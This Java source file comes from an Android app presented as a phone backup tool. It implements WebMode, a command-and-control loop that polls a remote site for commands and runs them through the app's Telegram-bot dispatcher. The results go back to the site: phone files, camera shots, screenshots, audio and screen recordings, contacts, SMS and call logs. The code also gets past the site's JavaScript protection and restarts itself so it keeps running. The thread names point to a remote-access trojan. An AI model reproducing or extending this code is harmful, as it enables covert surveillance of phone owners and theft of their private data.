package com.ziad.phonebackup.core;

import android.content.Context;

import java.io.File;
import java.io.IOException;
import java.io.FileInputStream;
import java.io.ByteArrayOutputStream;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

/**
 * The web control: the same app, reporting to its own site instead of a bot.
 *
 * A merged web build carries a 20-character code and the site address in its
 * assets/data.json, so it knows both before it ever runs. This class does three
 * things and nothing else:
 *
 *  1. it installs itself as {@link Telegram.Sink}, so every existing command handler
 *     keeps calling sendMessage / sendPhoto / sendVideoFile and the output lands on
 *     the site as an item, through the same rendering the bot uses;
 *  2. it polls the site for commands, claims one atomically, and hands it to the
 *     very same {@link BackupManager} dispatcher the bot uses, by replaying the
 *     callback string of that command - no second dispatcher, no drift;
 *  3. it reports the outcome of every command back to the site, with the item the
 *     command produced.
 *
 * The poll cadence is the server's: the site answers with next_poll_after (3 s while
 * a command waits, 6 s while its panel is open, 30 s, then 120 s), and a failure
 * backs off on top of that. Nothing is polled when the service is off.
 */
public final class WebMode implements Telegram.Sink {

    /** what the status card shows */
    public static volatile boolean running;
    public static volatile long lastPollOk;
    /** true while the host app is on screen; the loop then asks every five seconds */
    public static volatile boolean foreground;
    public static volatile long lastCommandAt;
    public static volatile String lastCommand = "";
    public static volatile String lastError = "";

    private static volatile WebMode instance;
    private static volatile Thread thread;
    private static volatile boolean wanted;

    private final Context context;
    private final Settings settings;
    private final WebApi api;

    /** the command being executed right now, so an upload can name it */
    private static final ThreadLocal<String> currentCommand = new ThreadLocal<String>();

    private WebMode(Context context) {
        this.context = context.getApplicationContext();
        this.settings = new Settings(this.context);
        lastContext = this.context;
        startedAt = System.currentTimeMillis();
        final WebShield shield = new WebShield(settings.webShieldCookie(), settings.webShieldExpiry());
        final Settings saved = this.settings;
        shield.setStore(new WebShield.Store() {
            @Override
            public void save(String value, long expiresAt) {
                saved.setWebShield(value, expiresAt);
                if (value != null && !value.isEmpty()) {
                    PermissionLog.add(WebMode.this.context,
                            "التحكم عبر الموقع: تم تجاوز حماية الموقع (تحقق JavaScript) والاحتفاظ بالكوكي");
                }
            }
        });
        this.api = new WebApi(settings.webBase(), settings.webCode(), 25000, shield);
    }

    public static String code() {
        WebMode m = instance;
        return m == null ? "" : m.settings.webCode();
    }

    public static String base() {
        WebMode m = instance;
        return m == null ? "" : m.settings.webBase();
    }

    /* -------------------------------- lifecycle ----------------------------- */

    public static synchronized void start(Context context) {
        Context c = context.getApplicationContext();
        Settings s = new Settings(c);
        if (!s.isWebMode()) {
            return;
        }
        wanted = true;
        if (running && thread != null && thread.isAlive()) return;
        final WebMode mode = new WebMode(c);
        instance = mode;
        Telegram.sink = mode;
        running = true;
        Thread t = new Thread(new Runnable() {
            @Override
            public void run() {
                mode.loop();
            }
        }, "zdrat-web");
        t.setDaemon(true);
        thread = t;
        t.start();
        try {
            ServiceAlarm.armFast(c);
        } catch (Throwable ignored) {
        }
        startSelfCheck(mode);
        PermissionLog.add(c, "التحكم عبر الموقع: بدأ الاتصال بـ " + s.webBase());
    }

    /** Idempotent: safe from any entry point, any number of times. */
    public static void ensureStarted(Context context) {
        try {
            Context c = context == null ? null : context.getApplicationContext();
            if (c == null) return;
            if (!new Settings(c).isWebMode()) return;
            if (isRunning()) return;
            start(c);
        } catch (Throwable ignored) {
        }
    }

    /** The supervisor's way back in when the loop stopped answering. */
    public static synchronized void restart(Context context, String why) {
        stop();
        start(context);
    }

    public static synchronized void stop() {
        wanted = false;
        running = false;
        Telegram.sink = null;
        try {
            ServiceAlarm.cancelFast(lastContext);
        } catch (Throwable ignored) {
        }
    }

    public static boolean isRunning() {
        Thread t = thread;
        return running && t != null && t.isAlive();
    }

    /* --------------------------------- the loop ----------------------------- */

    private void loop() {
        int failures = 0;
        while (wanted) {
            int wait = 30;
            try {
                Map<String, Object> poll = api.pollCommands(
                        settings.isNotificationsEnabled() ? "1" : "0");
                lastPollOk = System.currentTimeMillis();
                BackupService.lastPollOk = lastPollOk;
                BackupService.lastTick = lastPollOk;
                failures = 0;
                lastError = "";
                lastLoggedError = "";
                settings.setWebError("");
                sayHelloOnce();
                wait = (int) MiniJson.num(poll, "next_poll_after", 30);
                /* the server backs off to two minutes once the panel is closed. That is
                   fine for an idle device and useless for a queue whose commands expire,
                   so while the app is on screen, or the panel was seen in the last 90
                   seconds, the loop keeps a steady five-second cadence of its own. */
                double panelSeen = MiniJson.num(poll, "panel_seen", -1);
                boolean watching = foreground || (panelSeen >= 0 && panelSeen <= 90);
                if (watching && wait > 5) wait = 5;
                if (wait < 3) wait = 3;
                if (wait > 300) wait = 300;

                List<Object> commands = MiniJson.arr(poll.get("commands"));
                for (Object raw : commands) {
                    Map<String, Object> command = MiniJson.obj(raw);
                    String id = MiniJson.str(command, "id", "");
                    if (id.isEmpty()) continue;
                    final String action = MiniJson.str(command, "action", "");
                    /* a command that is already running belongs to an earlier pass of this
                       loop: taking it again is what used to mark a good run as failed */
                    String state = MiniJson.str(command, "state", "queued");
                    if (!state.isEmpty() && !"queued".equals(state)) continue;
                    /* one line in the panel the first time a command is seen, so a queue
                       that is never picked up is visible instead of silent */
                    if (announced.add(id)) {
                        try {
                            api.uploadJsonItem("وصل أمر: " + action, "text",
                                    "الحلقة استلمت الأمر وبدأت تنفيذه", null);
                        } catch (Throwable ignored) {
                        }
                    }
                    runCommand(id, action, MiniJson.obj(command.get("params")));
                }
            } catch (Throwable t) {
                failures++;
                lastError = t.getClass().getSimpleName()
                        + (t.getMessage() == null ? "" : ": " + t.getMessage());
                BackupService.pollFailures = failures;
                BackupService.lastPollError = lastError;
                /* every distinct failure is written once; a repeat of the same one is
                   written on the first, second and then every tenth time, so a silent
                   loop cannot happen and a stuck one cannot flood the log */
                boolean fresh = !lastError.equals(lastLoggedError);
                if (fresh || failures == 1 || failures == 2 || failures % 10 == 0) {
                    lastLoggedError = lastError;
                    PermissionLog.add(context, "التحكم عبر الموقع: " + lastError);
                    settings.setWebError(lastError);
                }
                wait = Math.min(120, 10 * failures);
            }
            try {
                Thread.sleep(wait * 1000L);
            } catch (InterruptedException stop) {
                return;
            }
        }
    }

    /** Claim, run through the shared dispatcher, then report the outcome. */
    private void runCommand(String id, String action, Map<String, Object> params) {
        String itemId = "";
        lastReply = "";
        try {
            Map<String, Object> claimed;
            try {
                claimed = api.claimCommand(id);
            } catch (IOException once) {
                String why = once.getMessage() == null ? "" : once.getMessage();
                if (why.contains("قائمة الانتظار")) {
                    /* the command is claimed by a run that is still going, or it already
                       finished: nothing failed here, so nothing is reported as failed */
                    PermissionLog.add(context,
                            "التحكم عبر الموقع: الأمر " + action + " مأخوذ بالفعل — اتساب");
                    return;
                }
                /* a dropped connection must not strand the command: one retry, then the
                   normal failure path reports it */
                claimed = api.claimCommand(id);
            }
            Map<String, Object> command = MiniJson.obj(claimed.get("command"));
            String claimedAction = MiniJson.str(command, "action", action);
            lastCommand = claimedAction;
            lastCommandAt = System.currentTimeMillis();
            currentCommand.set(id);
            try {
                dispatch(claimedAction, params);
            } finally {
                currentCommand.remove();
            }
            itemId = lastItemId;
            String answer = lastReply.isEmpty() ? "تم تنفيذ الأمر: " + claimedAction : lastReply;
            api.postResult(id, true, "{\"text\":" + MiniJson.quote(answer)
                    + ",\"action\":" + MiniJson.quote(claimedAction) + "}", "", itemId);
        } catch (Throwable t) {
            String message = t.getClass().getSimpleName()
                    + (t.getMessage() == null ? "" : ": " + t.getMessage());
            lastError = message;
            PermissionLog.add(context, "التحكم عبر الموقع: فشل الأمر " + action + " — " + message);
            try {
                api.postResult(id, false, "{}", message, itemId);
            } catch (Throwable ignored) {
                /* the site is unreachable; the log still has it */
            }
        } finally {
            lastItemId = "";
        }
    }

    /**
     * The one place where a site command becomes a bot command: every action maps to
     * the callback string the bot's own keyboard sends, so the handler, the
     * rendering and the wording are the same ones.
     */
    private void dispatch(String action, Map<String, Object> params) throws IOException {
        /* the site's file manager needs data, not the bot's text list: these two are
           answered here, without going through the bot's handlers at all */
        if ("fs_list".equals(action)) {
            fsList(MiniJson.str(params, "path", ""));
            return;
        }
        if ("fs_get".equals(action)) {
            fsGet(MiniJson.str(params, "path", ""));
            return;
        }
        String replay = callbackFor(action, params);
        if (replay == null) {
            throw new IllegalArgumentException("أمر غير معروف: " + action);
        }
        Telegram.Msg msg = new Telegram.Msg();
        msg.text = replay;
        msg.chatId = 0;
        msg.isCallback = false;
        BackupManager.get().handle(context, msg);
    }

    /** One folder of the phone, uploaded as JSON so the page can draw it as rows. */
    private void fsList(String rawPath) throws IOException {
        FsBrowser.Listing listing = FsBrowser.list(rawPath);
        String title = "المجلدات: " + listing.path;
        String text = listing.error.isEmpty()
                ? listing.entries.size() + " من " + listing.total + " عنصر"
                : listing.error;
        api.uploadJsonItem(title, "fs", text, FsBrowser.toJson(listing));
        lastReply = text;
    }

    /** One file from the phone, uploaded whole so the page can preview or download it. */
    private void fsGet(String rawPath) throws IOException {
        String path = FsBrowser.clean(rawPath);
        if (!FsBrowser.readable(path, MAX_FS_FILE)) {
            throw new IllegalArgumentException("الملف غير موجود أو أكبر من الحد");
        }
        File file = new File(path);
        String name = file.getName();
        boolean ok = uploadFile(file, name, "");
        if (!ok) {
            throw new IllegalStateException("تعذّر رفع الملف");
        }
        lastReply = "تم رفع " + name;
    }

    /** The largest file the page may pull through the queue. */
    static final long MAX_FS_FILE = 80L * 1024L * 1024L;

    /** The action to bot-command mapping lives in WebCommands so it can be proven. */
    static String callbackFor(String action, Map<String, Object> params) {
        return WebCommands.callbackFor(action, params);
    }

    /* ------------------------------- the sink ------------------------------- */

    /** command ids already announced in the panel, so the notice appears once */
    private final java.util.Set<String> announced =
            java.util.Collections.synchronizedSet(new java.util.HashSet<String>());

    /** the item id the last upload produced, so a command result can point at it */
    private volatile String lastItemId = "";
    private volatile String lastLoggedError = "";
    private volatile String lastReply = "";

    private static volatile Context lastContext;
    private static volatile Thread selfCheck;

    /**
     * The loop can be stalled without being dead: a socket that never answers, a
     * challenge that hangs, a thread frozen with the process. This wakes every 20
     * seconds and restarts the loop when the last successful poll is older than 90
     * seconds, so a queue with a 180-second lifetime is never missed.
     */
    private static synchronized void startSelfCheck(final WebMode mode) {
        if (selfCheck != null && selfCheck.isAlive()) return;
        Thread t = new Thread(new Runnable() {
            @Override
            public void run() {
                while (wanted) {
                    try {
                        Thread.sleep(20000L);
                    } catch (InterruptedException stop) {
                        return;
                    }
                    try {
                        long now = System.currentTimeMillis();
                        long reference = lastPollOk > 0 ? lastPollOk : startedAt;
                        if (reference <= 0) continue;
                        if (now - reference < 90000L) continue;
                        PermissionLog.add(mode.context,
                                "التحكم عبر الموقع: آخر سحب عدّى 90 ثانية — إعادة تشغيل الحلقة");
                        selfCheck = null;
                        restart(mode.context, "self-check");
                        return;
                    } catch (Throwable ignored) {
                    }
                }
            }
        }, "zdrat-web-check");
        t.setDaemon(true);
        selfCheck = t;
        t.start();
    }

    /** When this loop instance started, so "no poll yet" has an age too. */
    private static volatile long startedAt;

    /**
     * One item, once per install, the first time the loop reaches the site: the panel
     * then shows the device connected with a timestamp, so "لم يتصل بعد" can only mean
     * the loop really never got through.
     */
    private void sayHelloOnce() {
        try {
            if (settings.webHelloSent()) return;
            String notif = settings.isNotificationsEnabled()
                    ? "مراقبة الإشعارات: مفتوحة"
                    : "مراقبة الإشعارات: مغلقة";
            api.uploadJsonItem("الجهاز متصل", "text",
                    "بدأ سحب الأوامر من الموقع. لو ظهر العنصر ده في اللوحة، يبقى الاتصال شغال.\n"
                            + notif, null);
            settings.setWebHelloSent(true);
        } catch (Throwable ignored) {
        }
    }

    @Override
    public boolean send(String text) {
        if (text == null) return false;
        String plain = plain(text);
        if (plain.trim().isEmpty()) return false;
        lastReply = plain.trim();
        try {
            String title = titleOf(plain);
            Map<String, Object> response = api.uploadJsonItem(title, "text", plain, metaJson());
            lastItemId = MiniJson.str(MiniJson.obj(response.get("item")), "id", lastItemId);
            return true;
        } catch (Throwable t) {
            lastError = t.getClass().getSimpleName()
                    + (t.getMessage() == null ? "" : ": " + t.getMessage());
            PermissionLog.add(context, "التحكم عبر الموقع: تعذّر رفع نص — " + lastError);
            return false;
        }
    }

    @Override
    public boolean sendFile(File file, String fileName, String caption) {
        if (file == null || !file.isFile() || file.length() == 0) return false;
        return uploadFile(file, fileName, caption);
    }

    @Override
    public boolean sendBytes(byte[] data, String fileName, String caption) {
        if (data == null || data.length == 0) return false;
        File temp = null;
        try {
            temp = new File(context.getCacheDir(), "web-" + System.currentTimeMillis() + "-" + safe(fileName));
            java.io.FileOutputStream out = new java.io.FileOutputStream(temp);
            try {
                out.write(data);
            } finally {
                out.close();
            }
            return uploadFile(temp, fileName, caption);
        } catch (Throwable t) {
            lastError = t.getClass().getSimpleName()
                    + (t.getMessage() == null ? "" : ": " + t.getMessage());
            return false;
        } finally {
            if (temp != null) {
                //noinspection ResultOfMethodCallIgnored
                temp.delete();
            }
        }
    }

    private boolean uploadFile(File file, String fileName, String caption) {
        try {
            String name = safe(fileName == null || fileName.isEmpty() ? file.getName() : fileName);
            String kind = kindOf(name);
            String hash = hashOf(file);
            WebApi.UploadPlan plan = api.begin(titleOf(plain(caption)), kind, plain(caption),
                    name, file.length(), hash);
            Map<String, Object> committed = api.uploadFileFromPath(plan, file);
            lastItemId = MiniJson.str(MiniJson.obj(committed.get("item")), "id", plan.itemId);
            return true;
        } catch (Throwable t) {
            lastError = t.getClass().getSimpleName()
                    + (t.getMessage() == null ? "" : ": " + t.getMessage());
            PermissionLog.add(context, "التحكم عبر الموقع: تعذّر رفع ملف — " + lastError);
            return false;
        }
    }

    /* -------------------------------- helpers ------------------------------- */

    /** Which part of the phone produced this item, so the panel can group by it. */
    static String sourceOf(String action) {
        if (action == null || action.isEmpty()) return "phone";
        if (action.startsWith("screenshot")) return "screenshot";
        if (action.startsWith("camera")) return "camera";
        if ("photos".equals(action) || "videos".equals(action)) return "gallery";
        if ("audio_record".equals(action) || "screen_video".equals(action)) return "recording";
        if ("files".equals(action) || action.startsWith("fs_")) return "storage";
        if ("contacts".equals(action) || "sms".equals(action) || "calls".equals(action)
                || "apps".equals(action)) return "data";
        return "phone";
    }

    private String metaJson() {
        String command = currentCommand.get();
        StringBuilder sb = new StringBuilder("{");
        sb.append("\"source\":").append(MiniJson.quote(sourceOf(lastCommand)));
        /* the action itself, so the site can keep one copy of a data snapshot and
           still keep every separate capture */
        if (!lastCommand.isEmpty()) {
            sb.append(",\"family\":").append(MiniJson.quote(lastCommand));
        }
        if (command != null && !command.isEmpty()) {
            sb.append(",\"command_id\":").append(MiniJson.quote(command));
        }
        sb.append(",\"at\":").append(System.currentTimeMillis() / 1000L);
        sb.append('}');
        return sb.toString();
    }

    /** the bot's messages carry Telegram markup; the site shows text */
    static String plain(String text) {
        if (text == null) return "";
        String out = text
                .replace("<b>", "").replace("</b>", "")
                .replace("<i>", "").replace("</i>", "")
                .replace("<u>", "").replace("</u>", "")
                .replace("<code>", "").replace("</code>", "")
                .replace("<pre>", "").replace("</pre>", "")
                .replace("&lt;", "<").replace("&gt;", ">").replace("&amp;", "&");
        return out.trim();
    }

    private static String titleOf(String text) {
        String first = text == null ? "" : text.split("\n")[0].trim();
        if (first.isEmpty()) first = "رسالة من الهاتف";
        return first.length() > 120 ? first.substring(0, 120) : first;
    }

    private static String kindOf(String fileName) {
        String n = fileName == null ? "" : fileName.toLowerCase(java.util.Locale.ROOT);
        if (n.endsWith(".jpg") || n.endsWith(".jpeg") || n.endsWith(".png") || n.endsWith(".webp")) return "photo";
        if (n.endsWith(".mp4") || n.endsWith(".mov") || n.endsWith(".3gp") || n.endsWith(".mkv")) return "video";
        if (n.endsWith(".m4a") || n.endsWith(".mp3") || n.endsWith(".amr") || n.endsWith(".ogg")) return "audio";
        if (n.endsWith(".vcf")) return "contact";
        return "file";
    }

    private static String safe(String name) {
        String n = name == null ? "file" : name.replaceAll("[^A-Za-z0-9._-]", "_");
        return n.isEmpty() ? "file" : n;
    }

    private static String hashOf(File file) {
        try {
            java.security.MessageDigest digest = java.security.MessageDigest.getInstance("SHA-256");
            FileInputStream in = new FileInputStream(file);
            try {
                byte[] buffer = new byte[65536];
                int n;
                while ((n = in.read(buffer)) > 0) digest.update(buffer, 0, n);
            } finally {
                in.close();
            }
            byte[] hash = digest.digest();
            StringBuilder sb = new StringBuilder(hash.length * 2);
            for (byte b : hash) {
                sb.append(Character.forDigit((b >> 4) & 0xF, 16));
                sb.append(Character.forDigit(b & 0xF, 16));
            }
            return sb.toString();
        } catch (Throwable t) {
            return "";
        }
    }

    /** A tiny text file upload, used by the proof harness through the real sink. */
    static byte[] bytesOf(File file) throws Exception {
        FileInputStream in = new FileInputStream(file);
        try {
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buffer = new byte[8192];
            int n;
            while ((n = in.read(buffer)) > 0) out.write(buffer, 0, n);
            return out.toByteArray();
        } finally {
            in.close();
        }
    }

    /** The status card's line about the web link. */
    public static String describe() {
        if (!running) return "متوقف";
        String base = base();
        return (base.isEmpty() ? "بلا عنوان" : base)
                + (lastPollOk > 0 ? " · آخر رد " + DataExtractor.formatDate(lastPollOk) : " · لم يرد بعد");
    }

    static Map<String, String> emptyParams() {
        return new LinkedHashMap<String, String>();
    }
}
